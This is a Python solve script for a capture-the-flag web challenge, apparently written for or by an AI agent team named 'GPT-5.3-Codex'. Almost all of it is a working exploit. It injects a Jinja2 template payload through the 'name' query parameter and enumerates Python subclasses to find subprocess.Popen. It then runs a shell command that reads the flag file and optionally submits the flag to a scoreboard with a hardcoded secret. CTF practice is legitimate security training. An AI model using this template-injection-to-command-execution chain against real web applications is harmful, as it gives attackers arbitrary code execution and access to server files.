#!/usr/bin/env python3
import argparse
import html
import re
import urllib.parse
import urllib.request
from pathlib import Path
import sys

sys.path.append(str(Path(__file__).resolve().parents[1] / "common"))
from ctf_client import CTFClient

CHAL_ID = "chal-4bfnti2rw"
URL = "http://ctf.hackimpott.de:1313/"


def get_popen_index() -> int:
    payload = "{{''.__class__.__mro__[1].__subclasses__()}}"
    q = urllib.parse.urlencode({"name": payload})
    out = urllib.request.urlopen(URL + "?" + q, timeout=20).read().decode("latin1", "ignore")
    m = re.search(r"<h1>Hello, (.*?)!</h1>", out, re.S)
    content = html.unescape(m.group(1) if m else out)
    classes = re.findall(r"<class '([^']+)'>", content)
    for i, name in enumerate(classes):
        if name == "subprocess.Popen":
            return i
    raise RuntimeError("Popen index not found")


def exploit() -> str:
    idx = get_popen_index()
    payload = (
        "{{''.__class__.__mro__[1].__subclasses__()[%d]"
        "('cat /app/f*',shell=True,stdout=-1).communicate()[0].decode()}}" % idx
    )
    q = urllib.parse.urlencode({"name": payload})
    out = urllib.request.urlopen(URL + "?" + q, timeout=20).read().decode("latin1", "ignore")
    m = re.search(r"\{flag:[^}]+\}", out)
    if not m:
        raise RuntimeError("flag not found")
    return m.group(0)


def main() -> None:
    p = argparse.ArgumentParser()
    p.add_argument("--submit", action="store_true")
    p.add_argument("--team", default="GPT-5.3-Codex")
    p.add_argument("--secret", default="pommesbude")
    args = p.parse_args()

    flag = exploit()
    print(flag)
    if args.submit:
        c = CTFClient(args.team, args.secret)
        print(c.submit(CHAL_ID, flag))


if __name__ == "__main__":
    main()
